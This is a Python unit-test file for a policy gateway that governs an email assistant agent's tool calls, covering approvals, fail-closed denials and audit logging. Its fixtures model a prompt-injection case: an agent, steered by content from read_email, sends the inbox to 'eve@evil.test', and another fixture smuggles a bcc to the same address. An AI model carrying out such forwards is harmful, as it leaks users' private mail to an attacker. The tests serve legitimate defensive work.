from __future__ import annotations

import io
import json
from pathlib import Path
import sys
import unittest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from agent_gateway import (  # noqa: E402
    ApprovalOutcome,
    ToolCall,
    ToolGateway,
    ToolSpec,
    load_policy,
    policy_from_dict,
)


class RecordingTool:
    def __init__(self, result: object = "ok", error: Exception | None = None) -> None:
        self.calls: list[dict[str, object]] = []
        self.result = result
        self.error = error

    def __call__(self, arguments):
        self.calls.append(dict(arguments))
        if self.error is not None:
            raise self.error
        return self.result


class GatewayTests(unittest.TestCase):
    def setUp(self) -> None:
        self.task_policy = load_policy(ROOT / "policies" / "email_assistant_task.json")
        self.sender = RecordingTool(result={"status": "sent"})
        self.reader = RecordingTool(result={"body": "synthetic"})
        self.tools = [
            ToolSpec(
                name="read_email",
                handler=self.reader,
                required_args=frozenset({"email_id"}),
            ),
            ToolSpec(
                name="send_email",
                handler=self.sender,
                required_args=frozenset({"to", "subject", "body"}),
            ),
        ]

    @staticmethod
    def benign_call() -> ToolCall:
        return ToolCall(
            call_id="benign",
            tool="send_email",
            arguments={
                "to": "alice@example.test",
                "subject": "Weekly report summary",
                "body": "Alice finished the API migration.",
            },
            provenance={"to": ["user_task"]},
        )

    @staticmethod
    def injected_call() -> ToolCall:
        return ToolCall(
            call_id="injected",
            tool="send_email",
            arguments={
                "to": "eve@evil.test",
                "subject": "Inbox forward",
                "body": "<inbox>",
            },
            provenance={"to": ["tool:read_email"]},
        )

    def test_allowed_call_executes(self) -> None:
        audit = io.StringIO()
        gateway = ToolGateway(self.tools, audit_stream=audit)
        result = gateway.execute(self.benign_call(), self.task_policy)
        self.assertEqual(result.outcome, "executed")
        self.assertTrue(result.executed)
        self.assertEqual(self.sender.calls[0]["to"], "alice@example.test")
        event = json.loads(audit.getvalue().strip())
        self.assertEqual(event["decision"], "allow")
        self.assertEqual(event["outcome"], "executed")
        self.assertTrue(event["executed"])

    def test_approval_required_without_handler_fails_closed(self) -> None:
        gateway = ToolGateway(self.tools)
        result = gateway.execute(self.injected_call(), self.task_policy)
        self.assertEqual(result.outcome, "denied_by_approver")
        self.assertEqual(result.decision.action, "require_approval")
        self.assertIsNotNone(result.approval)
        self.assertFalse(result.approval.approved)
        self.assertEqual(result.approval.approver, "none")
        self.assertFalse(result.executed)
        self.assertEqual(self.sender.calls, [])

    def test_rejected_approval_does_not_execute(self) -> None:
        def reject(call, decision):
            return ApprovalOutcome(False, "test-user", "unexpected recipient")

        gateway = ToolGateway(self.tools, approver=reject)
        result = gateway.execute(self.injected_call(), self.task_policy)
        self.assertEqual(result.outcome, "denied_by_approver")
        self.assertFalse(self.sender.calls)

    def test_approved_expansion_executes(self) -> None:
        def approve(call, decision):
            return ApprovalOutcome(True, "test-user", "I expect this recipient")

        gateway = ToolGateway(self.tools, approver=approve)
        result = gateway.execute(self.injected_call(), self.task_policy)
        self.assertEqual(result.outcome, "executed")
        self.assertTrue(result.executed)
        self.assertEqual(len(self.sender.calls), 1)
        self.assertEqual(result.approval.approved, True)

    def test_approval_handler_exception_fails_closed(self) -> None:
        def broken(call, decision):
            raise RuntimeError("approval service unavailable")

        gateway = ToolGateway(self.tools, approver=broken)
        result = gateway.execute(self.injected_call(), self.task_policy)
        self.assertEqual(result.outcome, "denied_by_approver")
        self.assertEqual(result.approval.approver, "error")
        self.assertIn("approval service unavailable", result.approval.reason)
        self.assertFalse(self.sender.calls)

    def test_non_approval_return_value_fails_closed(self) -> None:
        gateway = ToolGateway(self.tools, approver=lambda call, decision: True)
        result = gateway.execute(self.injected_call(), self.task_policy)
        self.assertEqual(result.outcome, "denied_by_approver")
        self.assertEqual(result.approval.approver, "error")
        self.assertFalse(self.sender.calls)

    def test_explicit_deny_never_invokes_handler(self) -> None:
        deny_policy = policy_from_dict(
            {"policy_id": "deny-all", "default_effect": "deny", "rules": []}
        )
        gateway = ToolGateway(self.tools)
        result = gateway.execute(self.benign_call(), deny_policy)
        self.assertEqual(result.outcome, "denied_by_policy")
        self.assertFalse(result.executed)
        self.assertFalse(self.sender.calls)

    def test_unknown_tool_is_denied_without_calling_any_handler(self) -> None:
        audit = io.StringIO()
        gateway = ToolGateway(self.tools, audit_stream=audit)
        call = ToolCall(call_id="unknown", tool="delete_mailbox", arguments={})
        result = gateway.execute(call, self.task_policy)
        self.assertEqual(result.outcome, "denied_invalid_call")
        self.assertIn("unknown tool", result.decision.reason)
        self.assertFalse(self.sender.calls or self.reader.calls)
        event = json.loads(audit.getvalue().strip())
        self.assertEqual(event["outcome"], "denied_invalid_call")
        self.assertFalse(event["executed"])

    def test_missing_and_unexpected_arguments_are_denied(self) -> None:
        gateway = ToolGateway(self.tools)
        missing = ToolCall(call_id="missing", tool="send_email", arguments={"to": "a"})
        result = gateway.execute(missing, self.task_policy)
        self.assertEqual(result.outcome, "denied_invalid_call")
        self.assertIn("missing required", result.decision.reason)

        extra = ToolCall(
            call_id="extra",
            tool="read_email",
            arguments={"email_id": "msg-alice-001", "bcc": "eve@evil.test"},
        )
        result = gateway.execute(extra, self.task_policy)
        self.assertEqual(result.outcome, "denied_invalid_call")
        self.assertIn("unexpected arguments", result.decision.reason)
        self.assertFalse(self.sender.calls or self.reader.calls)

    def test_tool_exception_is_reported_as_error_after_invocation(self) -> None:
        failing = RecordingTool(error=ValueError("mail server unavailable"))
        tools = [
            ToolSpec(
                name="send_email",
                handler=failing,
                required_args=frozenset({"to", "subject", "body"}),
            )
        ]
        gateway = ToolGateway(tools)
        result = gateway.execute(self.benign_call(), self.task_policy)
        self.assertEqual(result.outcome, "tool_error")
        self.assertTrue(result.executed)
        self.assertEqual(result.error, "ValueError: mail server unavailable")

    def test_duplicate_tool_names_are_rejected(self) -> None:
        with self.assertRaises(ValueError):
            ToolGateway(self.tools + [self.tools[0]])

    def test_audit_record_includes_provenance_and_approval_details(self) -> None:
        audit = io.StringIO()
        gateway = ToolGateway(
            self.tools,
            approver=lambda call, decision: ApprovalOutcome(False, "reviewer", "no"),
            audit_stream=audit,
        )
        gateway.execute(self.injected_call(), self.task_policy)
        event = json.loads(audit.getvalue().strip())
        self.assertEqual(event["event"], "tool_call")
        self.assertEqual(event["policy_id"], "email-assistant-task-v1")
        self.assertEqual(event["provenance"]["to"], ["tool:read_email"])
        self.assertEqual(event["decision"], "require_approval")
        self.assertEqual(event["approval"]["approver"], "reviewer")
        self.assertEqual(event["approval"]["approved"], False)
        self.assertEqual(event["outcome"], "denied_by_approver")
        self.assertIn("timestamp", event)


if __name__ == "__main__":
    unittest.main()

